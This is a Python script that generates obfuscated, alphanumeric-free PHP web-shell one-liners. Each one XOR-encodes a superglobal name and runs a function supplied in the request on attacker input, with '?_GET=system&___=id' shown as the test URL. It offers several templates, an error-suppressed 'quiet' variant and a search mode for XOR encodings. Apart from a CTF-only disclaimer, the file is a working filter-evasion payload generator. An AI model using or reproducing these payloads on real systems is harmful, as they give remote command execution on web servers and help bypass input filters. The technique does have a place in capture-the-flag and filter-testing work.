#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
gen_php_sym.py - letters-free (symbols-only) obfuscated PHP $_GET one-liners.

Every generated snippet contains ZERO alphabetic characters:

    <?='';$_='`{{{'^'?<>/';${$_}[$_](${$_}['___']);
    # ?_GET=system&___=id

Tricks used
-----------
* `<?php` has letters, so the payload opens with `<?=`, which is always
  enabled (PHP >= 5.4) even when short_open_tag=Off.  `<?= x;` is parsed as
  `echo x;`, so a semicolon ends the echo and the rest of the file is a
  normal statement list.  `<?='';` emits nothing.
* `_GET` is produced by XOR-ing two punctuation-only strings.
* identifiers are `$` plus underscores (`$_`, `$__`, ...).
* array keys are runs of `_`: quoted `'___'`, XOR-encoded, or PHP<8 bareword
  `_._._` (undefined constant `_` concatenated).
* `~"\xa0"`, chr(), "\xNN" cannot be used here: they need the letters
  x, c, h, r.

For authorized CTF / lab use only.
"""

import argparse
import random
import re

# Printable ASCII punctuation, minus quote and backslash: no escaping needed.
SYMBOLS = tuple(
    chr(c) for c in range(0x21, 0x7F)
    if not chr(c).isalnum() and chr(c) not in "'\\"
)
SYMSET = frozenset(SYMBOLS)


def sq(s):
    """PHP single-quoted string literal."""
    return "'" + s.replace("\\", "\\\\").replace("'", "\\'") + "'"


def vv(name):
    """PHP variable variable that also accepts an array offset: ${$name}."""
    return "${$" + name + "}"


def sym_xor(target, rng):
    """Return `A^B` where A^B == target and A, B are punctuation only."""
    left = []
    right = []
    for ch in target:
        t = ord(ch)
        cands = [k for k in SYMBOLS if chr(ord(k) ^ t) in SYMSET]
        if not cands:
            raise ValueError("no symbol-only XOR pair for %r (U+%04X)" % (ch, t))
        k = rng.choice(cands)
        left.append(k)
        right.append(chr(ord(k) ^ t))
    a = "".join(left)
    b = "".join(right)
    assert len(a) == len(b) == len(target)
    assert all(ord(x) ^ ord(y) == ord(t) for x, y, t in zip(a, b, target))
    assert not re.search(r"[A-Za-z0-9]", a + b)
    return sq(a) + "^" + sq(b)


# ---------------------------------------------------------------------------
# payload shapes (all letters-free)
# ---------------------------------------------------------------------------

def t_classic(c):
    v, S, K = c["v"], c["S"], c["K"]
    return "<?='';$%s=%s;%s[$%s](%s[%s]);" % (v, S, vv(v), v, vv(v), K)


def t_alias(c):
    v, g, S, K = c["v"], c["g"], c["S"], c["K"]
    return "<?='';$%s=%s;$%s=%s;$%s[$%s]($%s[%s]);" % (v, S, g, vv(v), g, v, g, K)


def t_assign(c):
    v, g, S, K = c["v"], c["g"], c["S"], c["K"]
    return "<?='';$%s=%s;$%s=%s[$%s];$%s(%s[%s]);" % (v, S, g, vv(v), v, g, vv(v), K)


def t_keyvar(c):
    v, k, S, K = c["v"], c["k"], c["S"], c["K"]
    return "<?='';$%s=%s;$%s=%s;%s[$%s](%s[$%s]);" % (v, S, k, K, vv(v), v, vv(v), k)


def t_multiline(c):
    v, g, S, K = c["v"], c["g"], c["S"], c["K"]
    return "<?='';\n$%s=%s;\n$%s=%s;\n$%s[$%s]($%s[%s]);" % (
        v, S, g, vv(v), g, v, g, K)


def t_quiet(c):
    v, S, K = c["v"], c["S"], c["K"]
    return "<?='';@$%s=%s;@%s[$%s](%s[%s]);" % (v, S, vv(v), v, vv(v), K)


TEMPLATES = {
    "classic": t_classic,
    "alias": t_alias,
    "assign": t_assign,
    "keyvar": t_keyvar,
    "multiline": t_multiline,
    "quiet": t_quiet,
}


def key_expr(n, php, rng):
    """Return (expression, mode) for the runtime key '_' * n."""
    modes = ["quoted", "enc"]
    if php == "7":
        modes.append("bare")
    mode = rng.choice(modes)
    if mode == "bare":
        return ".".join(["_"] * n), mode
    if mode == "enc":
        return sym_xor("_" * n, rng), mode
    return sq("_" * n), mode


def build(rng, a):
    v, g, k = rng.sample(("_", "__", "___", "____"), 3)
    S = sym_xor(a.superglobal, rng)
    n = rng.randint(1, 6)
    K, mode = key_expr(n, a.php, rng)
    name = a.template if a.template != "auto" else rng.choice(tuple(TEMPLATES))
    code = TEMPLATES[name]({"v": v, "g": g, "k": k, "S": S, "K": K})
    return {
        "code": code,
        "decoded": "<?php ($%s['%s'])($%s['%s']);" % (
            a.superglobal, a.superglobal, a.superglobal, "_" * n),
        "url": "?%s=system&%s=id" % (a.superglobal, "_" * n),
        "php": ("PHP <= 7.4 (bareword constant key)" if mode == "bare"
                else "PHP 7.x / 8.x"),
        "template": name,
    }


def main(argv=None):
    ap = argparse.ArgumentParser(
        prog="gen_php_sym.py",
        description="Generate letters-free (symbols-only) obfuscated PHP "
                    "$_GET one-liners.",
        epilog="example: %(prog)s -n 5 --php 8 --explain --url",
    )
    ap.add_argument("-n", "--count", type=int, default=10)
    ap.add_argument("--seed", type=int)
    ap.add_argument("--template",
                    choices=("auto",) + tuple(TEMPLATES), default="auto")
    ap.add_argument("--php", choices=("7", "8"), default="8",
                    help="7 also allows PHP<8 bareword constant keys")
    ap.add_argument("--superglobal",
                    choices=("GET", "POST", "REQUEST", "COOKIE", "SERVER"),
                    default="GET")
    ap.add_argument("--search", metavar="TEXT",
                    help="print symbols-only XOR encodings for TEXT and exit")
    ap.add_argument("--explain", action="store_true")
    ap.add_argument("--url", action="store_true")
    a = ap.parse_args(argv)
    a.superglobal = "_" + a.superglobal

    rng = random.Random(a.seed)

    if a.search:
        print("# symbols-only XOR encodings for %r" % a.search)
        try:
            for _ in range(max(1, a.count)):
                print(sym_xor(a.search, rng))
        except ValueError as exc:
            print("# error: %s" % exc)
        return 0

    for _ in range(a.count):
        r = build(rng, a)
        if re.search(r"[A-Za-z]", r["code"]):
            raise SystemExit("internal error: letters leaked into payload")
        print(r["code"])
        if a.explain:
            print("    # decodes to : %s" % r["decoded"])
            print("    # compatible : %s" % r["php"])
            print("    # letters    : 0")
        if a.url:
            print("    # test       : %s" % r["url"])
        if a.explain or a.url:
            print()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
